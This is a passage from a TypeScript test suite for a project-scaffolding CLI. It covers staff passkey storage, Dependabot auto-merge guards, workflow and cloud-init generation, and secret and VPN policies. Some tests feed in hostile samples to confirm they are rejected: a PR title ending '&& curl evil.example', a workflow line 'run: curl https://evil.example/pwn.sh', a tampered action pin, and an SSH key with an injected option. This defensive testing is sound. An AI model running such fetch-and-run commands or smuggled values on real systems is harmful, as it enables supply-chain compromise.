            removeStaffMember: (id: string, actorEmail: string, actorRole?: string) => Promise<void>; removeStaffPasskey: (p: { staffId: string; passkeyId: string }) => Promise<unknown[] | null>; ensureStaffStateHydrated: () => Promise<void>; listStaffRoster: () => Array<{ id: string; email: string; passkeysCount: number }>
          }
          const inviteRes = await sessMod.inviteStaffMember(
            {
              name: 'Analyst',
              email: 'analyst@acme.example',
              role: 'readonly',
            },
            'owner@acme.example',
            'superadmin'
          )
          assert.equal(inviteRes.staff.email, 'analyst@acme.example')
          assert.equal(existsSync(mfaDirObstacle), false)

          // Seed webauthnPasskeys inside single atomic STAFF_STORE_PATH and verify removeStaffMember prunes them atomically
          const snapWithWa = JSON.parse(readFileSync(customStorePath, 'utf8')) as Record<string, unknown>
          snapWithWa.webauthnPasskeys = {
            bo_staff_02: [
              {
                id: 'cred_initial',
                credentialId: 'cred_initial',
                label: 'Laptop',
                publicKeySpkiBase64: 'abc',
                signCount: 0,
                createdAt: '2026-01-01T00:00:00.000Z',
              },
            ],
          }
          writeFileSync(customStorePath, JSON.stringify(snapWithWa), 'utf8')
          await sessMod.removeStaffMember('bo_staff_02', 'owner@acme.example', 'superadmin')
          const afterRemove = JSON.parse(readFileSync(customStorePath, 'utf8')) as {
            staff: Array<{ id: string }>
            removedStaffIds: string[]
            webauthnPasskeys: Record<string, unknown>
          }
          assert.equal(afterRemove.staff.some((s) => s.id === 'bo_staff_02'), false)
          assert.ok(afterRemove.removedStaffIds.includes('bo_staff_02'))
          assert.equal(Object.prototype.hasOwnProperty.call(afterRemove.webauthnPasskeys, 'bo_staff_02'), false)

          const snapLegacyPk = JSON.parse(readFileSync(customStorePath, 'utf8')) as { staff: Array<{ id: string; passkeys: unknown[] }> }
          snapLegacyPk.staff[0]!.passkeys = [{ id: 'pk_legacy_1', label: 'Legacy', createdAt: '2026-01-01T00:00:00.000Z', credentialId: 'cred_leg_1', publicKeySpkiBase64: 'abc', signCount: 1 }]
          writeFileSync(customStorePath, JSON.stringify(snapLegacyPk), 'utf8')
          await sessMod.ensureStaffStateHydrated()
          assert.equal(sessMod.listStaffRoster().find((s) => s.id === 'bo_owner_01')?.passkeysCount, 1)
          assert.deepEqual(await sessMod.removeStaffPasskey({ staffId: 'bo_owner_01', passkeyId: 'pk_legacy_1' }), [])
          assert.equal(sessMod.listStaffRoster().find((s) => s.id === 'bo_owner_01')?.passkeysCount, 0)
          assert.deepEqual(JSON.parse(readFileSync(customStorePath, 'utf8')).staff[0].passkeys, [])
          const [prevFetch, prevRedisUrl, prevRedisTok, evalCalls] = [globalThis.fetch, process.env.UPSTASH_REDIS_REST_URL, process.env.UPSTASH_REDIS_REST_TOKEN, [] as string[][]]
          let mockRemovedIds: string[] = []
          try {
            process.env.UPSTASH_REDIS_REST_URL = 'https://unit-test.upstash.io'; process.env.UPSTASH_REDIS_REST_TOKEN = 'tok_unit_test'
            globalThis.fetch = (async (input, init) => !String(input).endsWith('/pipeline')
              ? (evalCalls.push(JSON.parse(String(init?.body ?? '[]')) as string[]), new Response(JSON.stringify({ result: '[]' }), { status: 200, headers: { 'content-type': 'application/json' } }))
              : new Response(JSON.stringify([{ result: ['bo_staff_9', JSON.stringify({ ...seedSupport, id: 'bo_staff_9', email: 'redis-staff@acme.example' })] }, { result: mockRemovedIds }, { result: [] }, { result: [] }, { result: null }, { result: [] }]), { status: 200, headers: { 'content-type': 'application/json' } })) as typeof fetch
            for (const [rem, exp] of [[[], ['owner@acme.example', 'redis-staff@acme.example']], [['bo_owner_02', 'id_email:bo_owner_02:former@acme.example', 'email:former@acme.example'], ['owner@acme.example', 'redis-staff@acme.example']], [['bo_owner_02', 'id_email:bo_owner_02:owner@acme.example', 'email:owner@acme.example'], ['redis-staff@acme.example']], [['bo_owner_02'], ['redis-staff@acme.example']]] as const) {
              mockRemovedIds = [...rem]; await sessMod.ensureStaffStateHydrated()
              assert.deepEqual(sessMod.listStaffRoster().map((s) => s.email), [...exp])
              if (rem.length === 0) { await sessMod.removeStaffPasskey({ staffId: 'bo_owner_01', passkeyId: 'pk_legacy_1' }); assert.equal(evalCalls[0]?.includes('bo_owner_01') && evalCalls[0]?.includes('owner@acme.example'), true) }
            }
          } finally {
            globalThis.fetch = prevFetch
            if (prevRedisUrl === undefined) delete process.env.UPSTASH_REDIS_REST_URL; else process.env.UPSTASH_REDIS_REST_URL = prevRedisUrl
            if (prevRedisTok === undefined) delete process.env.UPSTASH_REDIS_REST_TOKEN; else process.env.UPSTASH_REDIS_REST_TOKEN = prevRedisTok
          }
        } finally {
          if (prevStoreEnv === undefined) delete process.env.BACKOFFICE_STAFF_STORE_PATH
          else process.env.BACKOFFICE_STAFF_STORE_PATH = prevStoreEnv
          if (prevOwnerEmail === undefined) delete process.env.BACKOFFICE_OWNER_EMAIL
          else process.env.BACKOFFICE_OWNER_EMAIL = prevOwnerEmail
          if (prevOwnerHash === undefined) delete process.env.BACKOFFICE_OWNER_PASSWORD_HASH
          else process.env.BACKOFFICE_OWNER_PASSWORD_HASH = prevOwnerHash
          if (prevFailWa === undefined) delete process.env.TEST_FAIL_WEBAUTHN_RENAME
          else process.env.TEST_FAIL_WEBAUTHN_RENAME = prevFailWa
        }
      } finally {
        rmSync(sessDir, { recursive: true, force: true })
      }
    } finally {
      rmSync(bootDir, { recursive: true, force: true })
    }
  } finally {
    rmSync(repoDir, { recursive: true, force: true })
  }
})

test('run-compiled-tests resolveSafeCompiledTestTargets maps .ts filters safely and blocks empty or out-of-root arguments', async () => {
  const { pathToFileURL } = await import('node:url')
  const runnerUrl = pathToFileURL(join(process.cwd(), 'scripts', 'run-compiled-tests.mjs')).href
  const runnerMod = (await import(runnerUrl)) as {
    resolveSafeCompiledTestTargets: (
      rawArgs: string[],
      defaultPatterns: string[],
      outDir?: string
    ) => { targets: string[]; forwardedNodeTestFlags: string[] }
  }

  const defaults = ['.test-build/test/*.test.js']
  const mapped = runnerMod.resolveSafeCompiledTestTargets(
    ['--default', '.test-build/test/*.test.js', '--', './test/core.test.ts', '--test-name-pattern=SemVer'],
    defaults
  )
  assert.deepEqual(mapped.targets, ['.test-build/test/core.test.js'])
  assert.deepEqual(mapped.forwardedNodeTestFlags, ['--test-name-pattern=SemVer'])

  const fallback = runnerMod.resolveSafeCompiledTestTargets(['--default', '.test-build/test/*.test.js'], defaults)
  assert.deepEqual(fallback.targets, defaults)

  assert.throws(
    () => runnerMod.resolveSafeCompiledTestTargets(['--', '   '], defaults),
    /Refusing empty test target argument/
  )
  assert.throws(
    () => runnerMod.resolveSafeCompiledTestTargets(['--', '../cli/test/cli.test.ts'], defaults),
    /resolves outside repository root/
  )
  assert.throws(
    () => runnerMod.resolveSafeCompiledTestTargets(['--out-dir', 'linked/output'], defaults),
    /Custom --out-dir is forbidden/
  )
})

test('STEP-014 hardening: anchored Dependabot guards, .githooks/pre-push, OIDC Marketplace tag-sign, dual-registry cosign, English payment copy, & Sentry/PostHog secret harmony', async () => {
  const {
    buildFourStageDesktopReleaseWorkflowYaml,
    buildFourStageDockerPublishWorkflowYaml,
    buildFourStageGitHubMarketplaceReleaseWorkflowYaml,
  } = await import('../src/distribution/index.ts')
  const { STUDIO_INTEGRATION_CATALOG } = await import('../src/integrations-catalog.ts')
  const { CREATE_PAYMENT_GATEWAY_CATALOG, createDefaultDistributionConfig } = await import(
    '../src/presets/preset-catalogs.ts'
  )

  // 1. Anchored OFFICIAL_EGGY_SINGLE_BUMP_RE rejects trailing payload text
  assert.equal(
    isOfficialEggyFirstPartyDependabotUpdate({
      title: 'chore(deps): bump @eggysh/core from 0.6.1 to 0.6.2 && curl evil.example',
    }),
    false
  )
  assert.equal(
    isOfficialEggyFirstPartyDependabotUpdate({
      title: 'chore(deps): bump @eggysh/core from 0.6.1 to 0.6.2 in /packages/core',
    }),
    true
  )

  // 2. evaluateDependabotPromoteSafetyGuard fails closed on truncated non-lockfile patches, run: lines, and @<40-hex>-suffix
  const strictPolicy = resolveDependabotPromoteConfig({
    blockOnWorkflowScriptChange: true,
    autoMergeOnlyMinorPatch: true,
  })
  const truncatedPkgGuard = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [{ filename: 'package.json' }],
    commitMessages: ['chore(deps): bump @eggysh/core from 0.6.1 to 0.6.2'],
    policy: strictPolicy,
  })
  assert.equal(truncatedPkgGuard.safeForAutoMerge, false)
  assert.ok(truncatedPkgGuard.reasons.includes('missing-or-truncated-patch:package.json'))

  const lockfileNoPatchGuard = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [{ filename: 'pnpm-lock.yaml' }],
    commitMessages: ['chore(deps): bump @eggysh/core from 0.6.1 to 0.6.2'],
    policy: strictPolicy,
  })
  assert.equal(lockfileNoPatchGuard.safeForAutoMerge, true)

  const suffixedShaGuard = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [
      {
        filename: '.github/workflows/ci.yml',
        patch: '+      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1-evil',
      },
    ],
    commitMessages: ['chore(deps): bump @eggysh/core from 0.6.1 to 0.6.2'],
    policy: strictPolicy,
  })
  assert.equal(suffixedShaGuard.safeForAutoMerge, false)
  assert.ok(suffixedShaGuard.reasons.includes('unpinned-workflow-action:.github/workflows/ci.yml'))

  const runScriptGuard = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [
      {
        filename: '.github/workflows/ci.yml',
        patch: '+      - run: curl https://evil.example/pwn.sh',
      },
    ],
    commitMessages: ['chore(deps): bump @eggysh/core from 0.6.1 to 0.6.2'],
    policy: strictPolicy,
  })
  assert.equal(runScriptGuard.safeForAutoMerge, false)
  assert.ok(runScriptGuard.reasons.includes('workflow-script-added:.github/workflows/ci.yml'))

  // 3. Default scaffolding configuration emits unified eggysh/gitops + .githooks/pre-push
  const defaultCfg = createDefaultUserConfiguration('fullstack')
  assert.equal(defaultCfg.workflowMode, 'unified-action')
  const artifacts = generateAllConfigurationArtifacts(defaultCfg)
  const prePush = artifacts.find((f) => f.path === '.githooks/pre-push')?.content ?? ''
  assert.match(prePush, /refs\/tags\/v\[0-9\]\*\.?\[0-9\]\*\.\[0-9\]\*/)
  assert.match(prePush, /direct push to protected branch/)

  // 4. Dual-registry Docker cosign signs all pushed repos & Desktop workflow has no fake echo matrix
  const distDefaults = createDefaultDistributionConfig()
  const dockerYml = buildFourStageDockerPublishWorkflowYaml({
    owner: 'acme',
    repoName: 'api',
    mainBranch: 'main',
    devBranch: 'dev',
    dockerConfig: { ...distDefaults.docker, registryTarget: 'dockerhub-and-ghcr', cosignOidcSign: true },
  })
  assert.match(dockerYml, /PUSH_REPOS: \$\{\{ steps\.meta\.outputs\.push_repos \}\}/)
  assert.match(dockerYml, /for repo in "\$\{TARGET_REPOS\[@\]\}"; do/)

  const desktopYml = buildFourStageDesktopReleaseWorkflowYaml({
    owner: 'acme',
    repoName: 'studio',
    devBranch: 'dev',
    desktopConfig: distDefaults.desktop,
  })
  assert.doesNotMatch(desktopYml, /desktop-multi-os-matrix:/)
  assert.doesNotMatch(desktopYml, /Prepared Desktop stage/)
  assert.match(desktopYml, /cargo metadata --manifest-path/)

  // 5. Marketplace workflow delegates cloud signing via release.yml, fails closed when cloud-signed tags are missing under REQUIRE_CLOUD_SIGN=true, and distinguishes signing_mode
  const mpYml = buildFourStageGitHubMarketplaceReleaseWorkflowYaml({
    hasGitHubApp: false,
    hasGitHubAction: true,
    owner: 'acme',
    repoName: 'acme-action',
    mainBranch: 'main',
    devBranch: 'dev',
    marketplaceConfig: distDefaults.githubMarketplace,
  })
  assert.match(mpYml, /delegateCloudSignViaReleaseWorkflow/)
  assert.match(mpYml, /actions\/workflows\/release\.yml\/dispatches/)
  assert.match(mpYml, /without producing cloud-signed tags/)
  assert.match(mpYml, /allAnnotatedVerified = false/)
  assert.match(mpYml, /isBrokerSignedTagObject/)
  assert.match(mpYml, /372145287\+eggyshbot@users\.noreply\.github\.com/)
  assert.match(mpYml, /skipFloatingFallback: true/)
  assert.doesNotMatch(mpYml, /TAG_STATUS_LABEL="[^"]*`/)
  assert.match(mpYml, /signing_mode=/)
  assert.match(mpYml, /tag_verified=/)

  // Behavioral check: under REQUIRE_CLOUD_SIGN=true, non-broker verified tags are rejected while @eggyshbot SSHSIG tags pass
  const scriptMatch = mpYml.match(/node -e '\n([\s\S]*?)\n {10}'\n\n {6}- id: package/)
  assert.ok(scriptMatch?.[1], 'Expected embedded signed_tag Node script in marketplace workflow')
  const fnPrefix = scriptMatch[1].split('(async () => {')[0]!
  const evalBrokerCheck = (
    tagPayload: Record<string, unknown>,
    envOverrides: Record<string, string>,
    expectedTag = 'v1.0.0'
  ) => {
    const out = execFileSync(
      process.execPath,
      [
        '-e',
        `${fnPrefix}\nconsole.log(JSON.stringify({ ok: isBrokerSignedTagObject(${JSON.stringify(tagPayload)}, process.env.REQUIRE_CLOUD_SIGN === "true", ${JSON.stringify(expectedTag)}) }));`,
      ],
      {
        encoding: 'utf8',
        env: { ...process.env, BROKER_URL: 'https://api.eggy.sh', CLOUD_SIGNER_EMAIL: '', ...envOverrides },
      }
    )
    return JSON.parse(out.trim()) as { ok: boolean }
  }
  assert.equal(
    evalBrokerCheck(
      {
        tag: 'v1.0.0',
        tagger: { name: 'Maintainer', email: 'alice@acme.example' },
        verification: {
          verified: true,
          reason: 'valid',
          signature: '-----BEGIN SSH SIGNATURE-----\nAAAA\n-----END SSH SIGNATURE-----',
          payload: 'object aaaa\ntype commit\ntag v1.0.0\ntagger Maintainer <alice@acme.example> 1 0000\n\nRelease\n',
        },
      },
      { REQUIRE_CLOUD_SIGN: 'true' }
    ).ok,
    false
  )
  const validBrokerTagObj = {
    tag: 'v1.0.0',
    tagger: { name: 'Eggy Bot', email: '372145287+eggyshbot@users.noreply.github.com' },
    verification: {
      verified: true,
      reason: 'valid',
      signature: '-----BEGIN SSH SIGNATURE-----\nAAAA\n-----END SSH SIGNATURE-----',
      payload:
        'object aaaa\ntype commit\ntag v1.0.0\ntagger Eggy Bot <372145287+eggyshbot@users.noreply.github.com> 1 +0000\n\nRelease\n',
    },
  }
  assert.equal(evalBrokerCheck(validBrokerTagObj, { REQUIRE_CLOUD_SIGN: 'true' }, 'v1.0.0').ok, true)
  assert.equal(evalBrokerCheck(validBrokerTagObj, { REQUIRE_CLOUD_SIGN: 'true' }, 'v1.0.1').ok, false)

  const boFiles = BlueprintsModule.buildRunnableBackofficeAppFiles({
    repoName: 'acme-app',
    brandName: 'Acme App',
    description: 'Acme App',
    prodOrigin: 'https://acme.example',
    shadcn: createDefaultShadcnConfiguration(),
  })
  const bootScript = new Map(boFiles).get('scripts/bootstrap-backoffice-owner.mjs') ?? ''
  const sessSrc = new Map(boFiles).get('apps/backoffice/lib/backoffice-session-server.ts') ?? ''
  assert.doesNotMatch(bootScript, /return string\.gsub\(encoded, escapedPattern, '\[\]'\)/)
  assert.doesNotMatch(sessSrc, /return string\.gsub\(encoded, escapedPattern, '\[\]'\)/)
  assert.match(bootScript, /local cleaned = string\.gsub\(encoded, escapedPattern, '\[\]'\)\s+return cleaned/)
  assert.match(sessSrc, /local cleaned = string\.gsub\(encoded, escapedPattern, '\[\]'\)\s+return cleaned/)
  assert.match(bootScript, /'bo:staff_state'/)
  assert.match(bootScript, /ERR_CORRUPT_LEGACY_STAFF_STATE/)

  // 6. 100% English payment gateway copy & Sentry/PostHog secret classification harmony
  for (const gw of CREATE_PAYMENT_GATEWAY_CATALOG) {
    assert.doesNotMatch(gw.summary, /\b(semua|dengan|verifikasi|Kartu|Gerai)\b/i)
    assert.doesNotMatch(gw.pricingUrl, /\/id(?:-ID)?\/(?:biaya|harga)/i)
  }
  const sentry = STUDIO_INTEGRATION_CATALOG.find((i) => i.id === 'sentry')
  assert.equal(sentry?.fields.find((f) => f.key === 'SENTRY_DSN')?.secret, false)
  assert.equal(sentry?.fields.find((f) => f.key === 'NEXT_PUBLIC_SENTRY_DSN')?.secret, false)
  assert.equal(sentry?.fields.find((f) => f.key === 'SENTRY_AUTH_TOKEN')?.secret, true)
  const posthog = STUDIO_INTEGRATION_CATALOG.find((i) => i.id === 'posthog')
  assert.equal(posthog?.fields.find((f) => f.key === 'POSTHOG_PROJECT_API_KEY')?.secret, true)
  assert.equal(posthog?.fields.find((f) => f.key === 'POSTHOG_PERSONAL_API_KEY')?.secret, true)
  assert.equal(posthog?.fields.find((f) => f.key === 'NEXT_PUBLIC_POSTHOG_KEY')?.secret, false)
})

test('STEP-015 unified SSoT helpers: CliError inheritance, validateProjectTypeInput, buildBackendEnvExampleContent, GPG-signed Tailscale cloud-init, & preset CSV parsers', async () => {
  const { CliError } = await import('../src/errors.ts')
  const { GitOpsError } = await import('../src/gitops.ts')
  const { buildBackendEnvExampleContent, createDefaultBackendConfiguration } = await import(
    '../src/backend-preset.ts'
  )
  const { buildCloudProvisioningScript, buildCoolifyCloudInitYaml } = await import(
    '../src/cloud-providers.ts'
  )
  const { validateProjectTypeInput } = await import('../src/shadcn-preset.ts')
  const {
    DESKTOP_ONLY_CLI_WARNING_TEXT,
    parseAdditionalDatabaseSpec,
    parsePaymentGatewaysCsv,
    parseProgrammingLanguagesCsv,
    parseSurfacesCsv,
  } = await import('../src/presets/index.ts')

  const gErr = new GitOpsError('validation failure')
  assert.equal(gErr instanceof CliError, true)
  assert.equal(gErr.exitCode, 1)
  assert.equal(DESKTOP_ONLY_CLI_WARNING_TEXT, 'available on Eggy desktop app')

  assert.equal(validateProjectTypeInput('fullstack'), 'fullstack')
  assert.equal(validateProjectTypeInput('web'), 'web-frontend')
  assert.throws(() => validateProjectTypeInput('mobile-ios'), (err: unknown) => {
    return err instanceof CliError && /Invalid --project-type 'mobile-ios'/.test(err.message)
  })

  const supaEnv = buildBackendEnvExampleContent({
    ...createDefaultBackendConfiguration(),
    database: 'postgres',
    databaseProvider: 'supabase',
    nestjsDevtools: true,
  })
  assert.match(supaEnv, /SUPABASE_PROJECT_REF=/)
  assert.match(supaEnv, /NESTJS_DEVTOOLS_ENABLED=true/)

  const cloudInit = buildCoolifyCloudInitYaml({
    sshPublicKey: 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleKey admin,injected=1',
    networkSecurity: 'tailscale',
  })
  assert.doesNotMatch(cloudInit, /tailscale\.com\/install\.sh \| sh/)
  assert.match(cloudInit, /pkgs\.tailscale\.com\/stable\/ubuntu\/noble\.noarmor\.gpg/)
  assert.doesNotMatch(cloudInit, /admin,injected=1/)
  assert.match(cloudInit, /admininjected=1/)

  const gcpScript = buildCloudProvisioningScript({ provider: 'google-cloud', instanceName: 'coolify-vm' })
  assert.match(gcpScript, /tr -d '\\r\\n,'/)

  assert.deepEqual(parseAdditionalDatabaseSpec('redis:ioredis:upstash-redis'), {
    engine: 'redis',
    orm: 'ioredis',
    provider: 'upstash-redis',
  })
  assert.deepEqual(parsePaymentGatewaysCsv('mitrans'), ['midtrans'])
  assert.throws(() => parsePaymentGatewaysCsv('xendit,midtrans'), CliError)
  assert.deepEqual(parseProgrammingLanguagesCsv('ts,golang,rust'), ['typescript', 'go', 'rust'])
  assert.equal(parseSurfacesCsv('landing,backoffice').landingPage, true)
  assert.equal(parseSurfacesCsv('landing,backoffice').backoffice, true)
  assert.equal(parseSurfacesCsv('landing,backoffice').dashboard, false)
})

test('strict system sync branch namespace: rejects non-main chore/sync-* branches, pins gitops v0.5.10, and enforces C-05 pr.yml workflow invariants', async () => {
  const { isSystemMainToDevSyncBranch, validatePullRequest } = await import('../src/gitops.ts')
  const { PUBLISHED_ACTION_REFS } = await import('../src/scaffolding/action-pins-and-config.ts')

  assert.equal(
    PUBLISHED_ACTION_REFS.eggyshGitops,
    'eggysh/gitops@63eaf6b43676872642694ee259d6188c3e43b8f1 # v0.5.10'
  )
  const prYml = readFileSync(new URL('../../.github/workflows/pr.yml', import.meta.url), 'utf8')
  assert.match(prYml, /ready_for_review,\s*converted_to_draft/)
  assert.match(prYml, /\/production/)
  assert.match(prYml, /\/sync-dev/)
  assert.match(prYml, /checks:\s*read/)
  assert.match(prYml, /statuses:\s*read/)
  assert.match(prYml, /id-token:\s*write/)
  assert.match(prYml, /mode:\s*pr-merge\s+use-oidc:\s*"true"/)
  assert.doesNotMatch(prYml, /pull_request\.merged\s*==\s*true/)
  assert.equal(isSystemMainToDevSyncBranch('chore/sync-main-v0-7-2', 'main'), true)
  assert.equal(isSystemMainToDevSyncBranch('chore/sync-trunk-v1-0-0', 'trunk'), true)
  assert.equal(isSystemMainToDevSyncBranch('chore/sync-core-v0-7-2', 'main'), false)
  assert.equal(isSystemMainToDevSyncBranch('chore/sync-main-', 'main'), false)

  const nonSystemSyncPr = validatePullRequest({
    prTitle: 'chore: update core templates',
    prBody: 'issues:\n- chore: update core templates (#186)',
    baseRef: 'dev',
    headRef: 'chore/sync-core-v0-7-2',
    isSameRepo: true,
    linkedIssues: [
      { number: 186, title: 'chore: update core templates', state: 'open', isPullRequest: false },
    ],
  })
  assert.equal(nonSystemSyncPr.ok, false)
  assert.match(nonSystemSyncPr.errors.join('\n'), /must match Issue\/Pull Request title .* 1:1/)
})

test('STEP-W9.1: customer Golden .coderabbit.yaml, Vercel key mutex, .githooks quotes, and env template regex', async () => {
  const { validateReviewerFeatureConfiguration } = await import('../src/features-preset.ts')
  const {
    assertNoClientExposedSecret,
    upsertVercelEnvVarPrivate,
    withVercelEnvKeyMutationLock,
  } = await import('../src/blueprints/secret-env-policy.ts')
  const { buildVerifySecurityScriptMjs } = await import('../src/blueprints/autopilot-and-tests.ts')
  const { buildPreCommitHookContent } = await import('../src/scaffolding/workflows-and-hooks.ts')

  // 1. Customer Golden .coderabbit.yaml anti-ping-pong profile + approveOnSkippedReview
  const defaultCr = buildCodeRabbitYamlContent({
    reviewer: validateReviewerFeatureConfiguration({ provider: 'coderabbit', plan: 'pro' }),
    mainBranch: 'main',
    devBranch: 'dev',
  })
  assert.match(defaultCr, /enable_prompt_for_ai_agents:\s*false/)
  assert.match(defaultCr, /auto_pause_after_reviewed_commits:\s*5/)
  assert.match(defaultCr, /approve_on_skipped_review:\s*false/)
  assert.match(defaultCr, /filePatterns:\n\s+-\s*"\.coderabbit\/CODE_INVARIANTS\.md"\n\s+-\s*"eggy\/\*\.md"/)
  for (const linter of ['biome', 'oxc', 'dotenvLint', 'languagetool', 'markdownlint', 'yamllint']) {
    assert.match(defaultCr, new RegExp(`${linter}:\\n\\s+enabled:\\s*false`))
  }
  const skippedApproveCr = buildCodeRabbitYamlContent({
    reviewer: validateReviewerFeatureConfiguration({
      provider: 'coderabbit',
      plan: 'pro',
      approveOnSkippedReview: true,
    }),
    mainBranch: 'main',
    devBranch: 'dev',
  })
  assert.match(skippedApproveCr, /approve_on_skipped_review:\s*true/)

  // 2. Client-exposed secret guard & Vercel per-key async mutex + teamSlug
  assert.throws(
    () => assertNoClientExposedSecret('NEXT_PUBLIC_TURNSTILE_SECRET_KEY', 'plain'),
    /client-exposed public prefix/
  )
  const order: string[] = []
  await Promise.all([
    withVercelEnvKeyMutationLock('k1', async () => {
      order.push('a:start')
      await new Promise((r) => setTimeout(r, 15))
      order.push('a:end')
    }),
    withVercelEnvKeyMutationLock('k1', async () => {
      order.push('b:start')
      order.push('b:end')
    }),
  ])
  assert.deepEqual(order, ['a:start', 'a:end', 'b:start', 'b:end'])

  const seenUrls: string[] = []
  const upRes = await upsertVercelEnvVarPrivate({
    apiBase: 'http://127.0.0.1:9999',
    token: 'tok',
    projectRef: 'prj_1',
    teamSlug: 'acme-team',
    key: 'APP_ENV',
    value: 'staging',
    targets: ['preview'],
    fetchFn: (async (url: string | URL) => {
      seenUrls.push(String(url))
      return new Response(JSON.stringify({ created: [] }), { status: 200 })
    }) as typeof fetch,
  })
  assert.equal(upRes.ok, true)
  assert.ok(seenUrls.some((u) => u.includes('slug=acme-team')))

  // 3. .githooks/pre-commit strip_edge_quotes & verify-security ALLOWED_ENV_TEMPLATE_RE
  const preCommit = buildPreCommitHookContent(['main', 'dev'])
  assert.match(preCommit, /strip_edge_quotes/)
  assert.match(preCommit, /\\\.env\(\[._-\]\[A-Za-z0-9._-\]\+\)\?/)
  const secScript = buildVerifySecurityScriptMjs('acme')
  assert.doesNotMatch(secScript, /template\|test/)
  assert.match(secScript, /\[._-\]\[A-Za-z0-9._-\]\+/)
})

test('STEP-W9.2: extracted native Backoffice templates (<1600L), CGNAT roaming ASN continuity, TOTP factor tag, and staff store helper', async () => {
  const { mkdtempSync, writeFileSync: writeTmp, rmSync: rmTmp } = await import('node:fs')
  const { tmpdir } = await import('node:os')
  const {
    collectConfiguredStaffStoreRelPaths,
    isConfiguredStaffStoreOrSidecarPath,
  } = await import('../src/backend-preset.ts')
  const boMod = await import('../src/blueprints/backoffice-scaffold.ts')
  const vpnMod = await import('../templates/backoffice/lib/vpn-access.ts')

  // 1. backoffice-scaffold.ts is < 1,600 lines and renders extracted scripts without internal Eggy headers
  const boScaffoldLines = readFileSync(
    join(process.cwd(), 'src', 'blueprints', 'backoffice-scaffold.ts'),
    'utf8'
  ).split('\n').length
  assert.ok(boScaffoldLines < 1600, `Expected backoffice-scaffold.ts < 1600 lines, got ${boScaffoldLines}`)

  const bootSrc = boMod.buildBackofficeOwnerBootstrapScriptMjs({
    brandName: 'Nova Cloud',
    backofficeOrigin: 'https://ops.nova.example',
  })
  assert.match(bootSrc, /const TOTP_ISSUER = "Nova Cloud Backoffice"/)
  assert.match(bootSrc, /const DEFAULT_ORIGIN = "https:\/\/ops\.nova\.example"/)
  assert.doesNotMatch(bootSrc, /@author Muhammad Rendra/)

  const provSrc = boMod.buildBackofficeProvisionScriptMjs({
    brandName: 'Nova Cloud',
    repoName: 'nova-cloud',
    backofficeOrigin: 'https://ops.nova.example',
  })
  assert.ok(provSrc.startsWith('#!/usr/bin/env node\n'), 'Expected shebang on line 1')
  assert.match(provSrc, /const DEFAULT_PROJECT = "nova-cloud-backoffice"/)
  assert.doesNotMatch(provSrc, /@author Muhammad Rendra/)

  // 2. Opt-in Tailscale CGNAT Tier-2 matches ASN across carrier country tags (roaming) & blocks mismatched ASNs
  vpnMod.clearTailscaleControlPlaneCacheForTests()
  const cgnatEnv = {
    VERCEL: '1',
    BACKOFFICE_REQUIRE_VPN: '1',
    BACKOFFICE_TAILSCALE_ALLOW_PUBLIC_ENDPOINTS: '1',
    BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN: '1',
    BACKOFFICE_TAILSCALE_API_KEY: 'tskey-api-test-123456',
    BACKOFFICE_OWNER_EMAIL: 'owner@nova.example',
  }
  const roamingVerdict = await vpnMod.evaluateBackofficeVpnAccessAsync(
    {
      url: 'https://ops.nova.example/login',
      headers: {
        'x-vercel-forwarded-for': '203.0.114.25',
        'sec-ch-ua-platform': '"iOS"',
      },
    },
    cgnatEnv,
    {
      fetchImpl: (async () =>
        new Response(
          JSON.stringify({
            devices: [
              {
                authorized: true,
                connectedToControl: true,
                user: 'owner@nova.example',
                os: 'iOS',
                clientConnectivity: { endpoints: ['198.51.101.40:41641'] },
              },
            ],
          }),
          { status: 200 }
        )) as typeof fetch,
      resolveTxtImpl: async (hostname: string) =>
        hostname.startsWith('114.0.203.')
          ? [['45899 | 203.0.114.0/24 | SG | apnic | 2020-01-01']]
          : [['45899 | 198.51.101.0/24 | ID | apnic | 2020-01-01']],
    }
  )
  assert.equal(roamingVerdict.allowed, true)
  assert.equal(roamingVerdict.reason, 'tailscale_control_plane_cgnat_asn')

  // 3. TOTP factor digest is bound into session credTag in backoffice-session-server.ts
  const sessionServerSrc = readFileSync(
    join(process.cwd(), 'templates', 'backoffice', 'lib', 'backoffice-session-server.ts'),
    'utf8'
  )
  assert.match(sessionServerSrc, /export function computeStaffTotpFactorTag\(/)
  assert.match(sessionServerSrc, /computeStaffTotpFactorTag\(account\)/)

  // 4. collectConfiguredStaffStoreRelPaths & isConfiguredStaffStoreOrSidecarPath
  const tmpRepo = mkdtempSync(join(tmpdir(), 'eggy-staff-store-'))
  try {
    writeTmp(
      join(tmpRepo, '.env.local'),
      'export BACKOFFICE_STAFF_STORE_PATH="data/staff\\$1.json" # inline comment\n',
      'utf8'
    )
    const rels = collectConfiguredStaffStoreRelPaths(tmpRepo, {})
    assert.deepEqual(rels, ['data/staff$1.json'])
    assert.equal(isConfiguredStaffStoreOrSidecarPath('data/staff$1.json', rels), true)
    assert.equal(isConfiguredStaffStoreOrSidecarPath('data/staff$1.json.bak', rels), true)
    assert.equal(isConfiguredStaffStoreOrSidecarPath('data/other/staff$1.json', rels), false)

    writeTmp(join(tmpRepo, '.env'), 'BACKOFFICE_STAFF_STORE_PATH="$HOME/staff.json"\n', 'utf8')
    assert.throws(() => collectConfiguredStaffStoreRelPaths(tmpRepo, {}), /unescaped '\$'/)
    writeTmp(join(tmpRepo, '.env'), 'BACKOFFICE_STAFF_STORE_PATH="."\n', 'utf8')
    assert.throws(() => collectConfiguredStaffStoreRelPaths(tmpRepo, {}), /repository root/)
  } finally {
    rmTmp(tmpRepo, { recursive: true, force: true })
  }
})

test('STEP-W9.3: preset-token-legacy-decoders decodes legacy v1/v2/v3 tokens and rejects corrupted checksums', async () => {
  const { decodeEggyCreatePresetToken } = await import('../src/presets/preset-token-codec.ts')
  const {
    computeLegacyPresetFnv1a12,
    computeLegacyPresetFnv1a16,
    computeLegacyPresetFnv1aHex8,
    decodeLegacyEggyV1PresetToken,
  } = await import('../src/presets/preset-token-legacy-decoders.ts')

  // 1. Legacy v1 token (`eggy1_<base64url>_<fnv1a8>`)
  const v1PayloadB64 = Buffer.from(
    JSON.stringify({ v: 1, a: 'backend', dp: ['coolify', 'hetzner', '', 1] }),
    'utf8'
  ).toString('base64url')
